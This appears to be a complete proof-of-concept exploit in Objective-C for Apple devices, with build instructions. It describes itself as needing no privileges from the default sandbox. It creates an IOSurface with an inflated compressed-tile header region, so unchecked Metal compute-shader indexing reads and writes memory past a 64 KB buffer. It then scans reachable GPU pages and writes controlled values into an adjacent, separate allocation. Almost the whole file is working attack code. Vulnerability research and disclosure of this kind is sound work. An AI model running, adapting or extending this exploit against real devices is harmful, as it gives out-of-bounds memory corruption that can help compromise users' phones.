/*
 * Metal Compute Shader OOB Memory Access — Proof of Concept
 *
 * Demonstrates cross-allocation read/write via unchecked buffer
 * indexing in Metal compute shaders paired with IOSurface-backed
 * buffers using inflated compressed tile header regions.
 *
 * Confirmed: iPhone 15 Pro (A17 Pro) iOS 26.1,
 *            iPhone 17 Pro (A19 Pro) iOS 26.6.1,
 *            iPhone 11 (A13 Bionic) iOS 27.3b1,
 *            iOS 27.3 beta — still vulnerable.
 *
 * Privileges: none. Default sandbox, zero entitlements.
 *
 * Build (cross-compile from macOS):
 *   clang -arch arm64 -isysroot $(xcrun --sdk iphoneos --show-sdk-path) \
 *     -miphoneos-version-min=17.0 -fobjc-arc \
 *     -framework Metal -framework IOSurface -framework Foundation \
 *     -framework CoreFoundation -O2 -o gpu_oob_poc gpu_oob_poc.m
 */

#import <Foundation/Foundation.h>
#import <Metal/Metal.h>
#import <IOSurface/IOSurfaceRef.h>
#include <stdio.h>
#include <string.h>

#define BUF_SIZE    0x10000
#define SCAN_STEP   0x1000

#define LOG(fmt, ...) printf("[POC] " fmt "\n", ##__VA_ARGS__)

static NSString *shaderSrc =
    @"#include <metal_stdlib>\n"
     "using namespace metal;\n"
     "kernel void rd(device uint *buf [[buffer(0)]], "
     "device uint *out [[buffer(1)]], "
     "constant uint &idx [[buffer(2)]]) { out[0] = buf[idx]; }\n"
     "kernel void wr(device uint *buf [[buffer(0)]], "
     "constant uint &idx [[buffer(1)]], "
     "constant uint &val [[buffer(2)]]) { buf[idx] = val; }\n";

static uint64_t get_gpu_address(id<MTLBuffer> buf) {
    SEL sel = NSSelectorFromString(@"gpuAddress");
    if (![buf respondsToSelector:sel]) return 0;
    NSInvocation *inv = [NSInvocation invocationWithMethodSignature:
        [(NSObject *)buf methodSignatureForSelector:sel]];
    [inv setSelector:sel];
    [inv setTarget:buf];
    [inv invoke];
    uint64_t addr = 0;
    [inv getReturnValue:&addr];
    return addr;
}

static uint32_t gpu_read(id<MTLCommandQueue> q,
                         id<MTLComputePipelineState> pipe,
                         id<MTLBuffer> buf, id<MTLBuffer> out,
                         uint32_t idx) {
    id<MTLCommandBuffer> cmd = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cmd computeCommandEncoder];
    [enc setComputePipelineState:pipe];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBuffer:out offset:0 atIndex:1];
    [enc setBytes:&idx length:4 atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1,1,1)
        threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [enc endEncoding];
    [cmd commit];
    [cmd waitUntilCompleted];
    if (cmd.status == MTLCommandBufferStatusError) return 0xDEAD;
    return ((uint32_t *)[out contents])[0];
}

static void gpu_write(id<MTLCommandQueue> q,
                      id<MTLComputePipelineState> pipe,
                      id<MTLBuffer> buf, uint32_t idx, uint32_t val) {
    id<MTLCommandBuffer> cmd = [q commandBuffer];
    id<MTLComputeCommandEncoder> enc = [cmd computeCommandEncoder];
    [enc setComputePipelineState:pipe];
    [enc setBuffer:buf offset:0 atIndex:0];
    [enc setBytes:&idx length:4 atIndex:1];
    [enc setBytes:&val length:4 atIndex:2];
    [enc dispatchThreadgroups:MTLSizeMake(1,1,1)
        threadsPerThreadgroup:MTLSizeMake(1,1,1)];
    [enc endEncoding];
    [cmd commit];
    [cmd waitUntilCompleted];
}

/* IOSurface property list: compressed tiles, 1 GB header region per slice,
 * 4 slices → GPU VA mapping far exceeds the 64 KB physical allocation. */
static const char *iosurface_xml =
    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>"
    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" "
    "\"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">"
    "<plist version=\"1.0\"><dict>"
    "<key>IOSurfaceWidth</key><integer>64</integer>"
    "<key>IOSurfaceHeight</key><integer>64</integer>"
    "<key>IOSurfaceBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePixelFormat</key><integer>1111970369</integer>"
    "<key>IOSurfaceAllocSize</key><integer>65536</integer>"
    "<key>IOSurfaceSliceCount</key><integer>4</integer>"
    "<key>IOSurfacePlaneInfo</key><array><dict>"
    "<key>IOSurfacePlaneWidth</key><integer>64</integer>"
    "<key>IOSurfacePlaneHeight</key><integer>64</integer>"
    "<key>IOSurfacePlaneBytesPerElement</key><integer>4</integer>"
    "<key>IOSurfacePlaneBytesPerRow</key><integer>512</integer>"
    "<key>IOSurfacePlaneSize</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressionType</key><integer>4</integer>"
    "<key>IOSurfacePlaneDataRegionBytesPerSlice</key><integer>16384</integer>"
    "<key>IOSurfacePlaneHeaderRegionBytesPerSlice</key><integer>1073741824</integer>"
    "<key>IOSurfacePlaneCompressedTileWidth</key><integer>32</integer>"
    "<key>IOSurfacePlaneCompressedTileHeight</key><integer>32</integer>"
    "<key>IOSurfacePlaneBytesPerCompressedTileHeader</key><integer>8</integer>"
    "<key>IOSurfacePlaneBytesPerTileData</key><integer>4096</integer>"
    "<key>IOSurfacePlaneWidthInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneHeightInCompressedTiles</key><integer>2</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfTileData</key><integer>8192</integer>"
    "<key>IOSurfacePlaneCompressedTileHeaderRegionOffset</key><integer>65536</integer>"
    "<key>IOSurfacePlaneCompressedTileDataRegionOffset</key><integer>0</integer>"
    "<key>IOSurfacePlaneBytesPerRowOfCompressedTileHeaderGroups</key><integer>0</integer>"
    "</dict></array></dict></plist>";

int main(int argc, char **argv) {
    @autoreleasepool {

    LOG("=== Metal Compute Shader OOB PoC ===");

    /* --- Metal setup --- */
    id<MTLDevice> dev = MTLCreateSystemDefaultDevice();
    if (!dev) { LOG("FAIL: no Metal device"); return 1; }
    LOG("GPU: %s", [[dev name] UTF8String]);

    NSError *err = nil;
    id<MTLLibrary> lib = [dev newLibraryWithSource:shaderSrc options:nil error:&err];
    if (!lib) { LOG("FAIL: shader compile: %s", [[err description] UTF8String]); return 1; }
    id<MTLComputePipelineState> rdPipe =
        [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"rd"] error:&err];
    id<MTLComputePipelineState> wrPipe =
        [dev newComputePipelineStateWithFunction:[lib newFunctionWithName:@"wr"] error:&err];
    id<MTLCommandQueue> queue = [dev newCommandQueue];
    id<MTLBuffer> outBuf = [dev newBufferWithLength:16 options:MTLResourceStorageModeShared];

    /* --- IOSurface creation (amplified GPU VA via compressed tile headers) --- */
    NSData *xmlData = [NSData dataWithBytes:iosurface_xml length:strlen(iosurface_xml)];
    CFPropertyListRef plist = CFPropertyListCreateWithData(
        kCFAllocatorDefault, (__bridge CFDataRef)xmlData,
        kCFPropertyListImmutable, NULL, NULL);
    IOSurfaceRef surf = IOSurfaceCreate((CFDictionaryRef)plist);
    CFRelease(plist);
    if (!surf) { LOG("FAIL: IOSurfaceCreate"); return 1; }

    IOSurfaceLock(surf, 0, NULL);
    void *base = IOSurfaceGetBaseAddress(surf);
    IOSurfaceUnlock(surf, 0, NULL);
    if (!base) { LOG("FAIL: no base address"); return 1; }

    LOG("IOSurface id=%u alloc=0x%zx base=%p",
        IOSurfaceGetID(surf), IOSurfaceGetAllocSize(surf), base);

    /* wrap IOSurface as MTLBuffer (f1) */
    id<MTLBuffer> f1 = [dev newBufferWithBytesNoCopy:base
                                               length:BUF_SIZE
                                              options:MTLResourceStorageModeShared
                                          deallocator:nil];
    uint64_t f1ga = get_gpu_address(f1);
    LOG("f1 gpuAddr = 0x%llx (physical: 64 KB)", f1ga);

    /* control buffer — separate allocation, adjacent in GPU VA */
    id<MTLBuffer> ctrl = [dev newBufferWithLength:BUF_SIZE
                                          options:MTLResourceStorageModeShared];
    memset([ctrl contents], 0, BUF_SIZE);
    uint64_t ctrlga = get_gpu_address(ctrl);
    LOG("ctrl gpuAddr = 0x%llx", ctrlga);

    uint64_t delta = (f1ga < ctrlga) ? (ctrlga - f1ga) : (f1ga - ctrlga);
    LOG("delta = 0x%llx (%llu KB)", delta, delta / 1024);

    /* ── Step 1: raw OOB read/write beyond buffer boundary ── */
    LOG("");
    LOG("--- Step 1: raw OOB past MTLBuffer boundary ---");
    LOG("MTLBuffer length = 0x%x (%u bytes)", BUF_SIZE, BUF_SIZE);

    uint32_t probes[] = { 0x4000, 0x10000, 0x40000, 0x80000, 0x100000 };
    int oob_rw = 0;
    for (int i = 0; i < 5; i++) {
        uint32_t idx = probes[i];
        uint32_t byte_off = idx * 4;
        uint32_t orig = gpu_read(queue, rdPipe, f1, outBuf, idx);
        uint32_t marker = 0xAA000000 | i;
        gpu_write(queue, wrPipe, f1, idx, marker);
        uint32_t back = gpu_read(queue, rdPipe, f1, outBuf, idx);
        gpu_write(queue, wrPipe, f1, idx, orig);
        int rw = (back == marker);
        if (rw) oob_rw++;
        LOG("  byte +0x%06x: %s  (wrote 0x%08x, read 0x%08x)",
            byte_off, rw ? "OOB-RW" : "------", marker, back);
    }
    LOG("OOB read/write confirmed at %d/5 offsets past buffer end", oob_rw);

    /* ── Step 2: GPU VA space scan — show accessible page count ── */
    LOG("");
    LOG("--- Step 2: GPU VA scan (pages accessible from f1 OOB) ---");
    int readable = 0, writable = 0;
    for (int page = 1; page <= 128; page++) {
        uint32_t bi = page * SCAN_STEP;
        uint32_t v0 = gpu_read(queue, rdPipe, f1, outBuf, bi);
        uint32_t v1 = gpu_read(queue, rdPipe, f1, outBuf, bi + 1);
        if (v0 == 0 && v1 == 0 && v0 != 0xDEAD) continue;
        if (v0 == 0xDEAD) continue;
        readable++;
        uint32_t orig = v0;
        gpu_write(queue, wrPipe, f1, bi, 0xF2F2F2F2);
        uint32_t rb = gpu_read(queue, rdPipe, f1, outBuf, bi);
        gpu_write(queue, wrPipe, f1, bi, orig);
        if (rb == 0xF2F2F2F2) writable++;
    }
    LOG("Accessible pages: %d readable, %d writable (16 KB step, 128 pages scanned)", readable, writable);
    LOG("Total OOB reach: ~%d KB of GPU VA beyond 64 KB allocation", writable * 16);

    /* ── Step 3: cross-object write — f1 OOB into ctrl ── */
    LOG("");
    LOG("--- Step 3: cross-object write (f1 → ctrl) ---");

    if (f1ga >= ctrlga || delta >= 0x10000000) {
        LOG("SKIP: layout not suitable (f1 must be lower with small delta)");
        CFRelease(surf);
        return 1;
    }

    uint32_t xidx = (uint32_t)(delta / 4);

    /* single-word cross-object */
    uint32_t marker = 0xC0FFEE42;
    gpu_write(queue, wrPipe, f1, xidx, marker);
    uint32_t gpu_v = gpu_read(queue, rdPipe, ctrl, outBuf, 0);
    LOG("Wrote 0x%08x via f1[0x%x]", marker, xidx);
    LOG("GPU reads ctrl[0] = 0x%08x %s", gpu_v,
        gpu_v == marker ? "*** CROSS-OBJECT CONFIRMED (GPU) ***" : "");

    usleep(2000);
    uint32_t cpu_v = ((uint32_t *)[ctrl contents])[0];
    LOG("CPU reads ctrl[0] = 0x%08x %s", cpu_v,
        cpu_v == marker ? "*** CROSS-OBJECT CONFIRMED (CPU) ***" : "");

    /* scan around delta if exact index missed */
    if (gpu_v != marker) {
        LOG("scanning around delta...");
        int32_t scan[] = { -1, 1, -2, 2, -4, 4, -0x400, 0x400, -0x800, 0x800, -0x1000, 0x1000 };
        for (int k = 0; k < 12; k++) {
            uint32_t tidx = xidx + scan[k];
            gpu_write(queue, wrPipe, f1, tidx, marker);
            uint32_t v = gpu_read(queue, rdPipe, ctrl, outBuf, 0);
            gpu_write(queue, wrPipe, f1, tidx, 0);
            if (v == marker) {
                LOG("HIT at f1[0x%x] (offset %+d)", tidx, scan[k]);
                xidx = tidx;
                break;
            }
        }
    }
    gpu_write(queue, wrPipe, f1, xidx, 0);

    /* ── Step 4: multi-word controlled write ── */
    LOG("");
    LOG("--- Step 4: controlled multi-word write (16 dwords) ---");
    for (int w = 0; w < 16; w++)
        gpu_write(queue, wrPipe, f1, xidx + w, 0xBEEF0000 | w);

    usleep(2000);
    int gpu_ok = 0, cpu_ok = 0;
    uint32_t *cd = (uint32_t *)[ctrl contents];
    for (int w = 0; w < 16; w++) {
        uint32_t expect = 0xBEEF0000 | w;
        uint32_t gv = gpu_read(queue, rdPipe, ctrl, outBuf, w);
        if (gv == expect) gpu_ok++;
        if (cd[w] == expect) cpu_ok++;
    }
    LOG("GPU verify: %d/16 match", gpu_ok);
    LOG("CPU verify: %d/16 match", cpu_ok);

    for (int w = 0; w < 16; w++)
        gpu_write(queue, wrPipe, f1, xidx + w, 0);

    /* ── Summary ── */
    LOG("");
    LOG("=== Results ===");
    LOG("OOB access:       %d/5 offsets past buffer boundary", oob_rw);
    LOG("Accessible pages: %d readable, %d writable", readable, writable);
    LOG("Cross-object GPU: %s", gpu_ok == 16 ? "16/16 CONFIRMED" : "PARTIAL");
    LOG("Cross-object CPU: %s", cpu_ok == 16 ? "16/16 CONFIRMED" : "PARTIAL");
    LOG("");
    LOG("Root cause: Metal compute shaders emit unchecked buffer loads/stores.");
    LOG("IOSurface compressed tile headers inflate GPU VA mapping beyond the");
    LOG("physical allocation, exposing adjacent allocations to OOB access.");

    CFRelease(surf);
    return 0;
    }
}
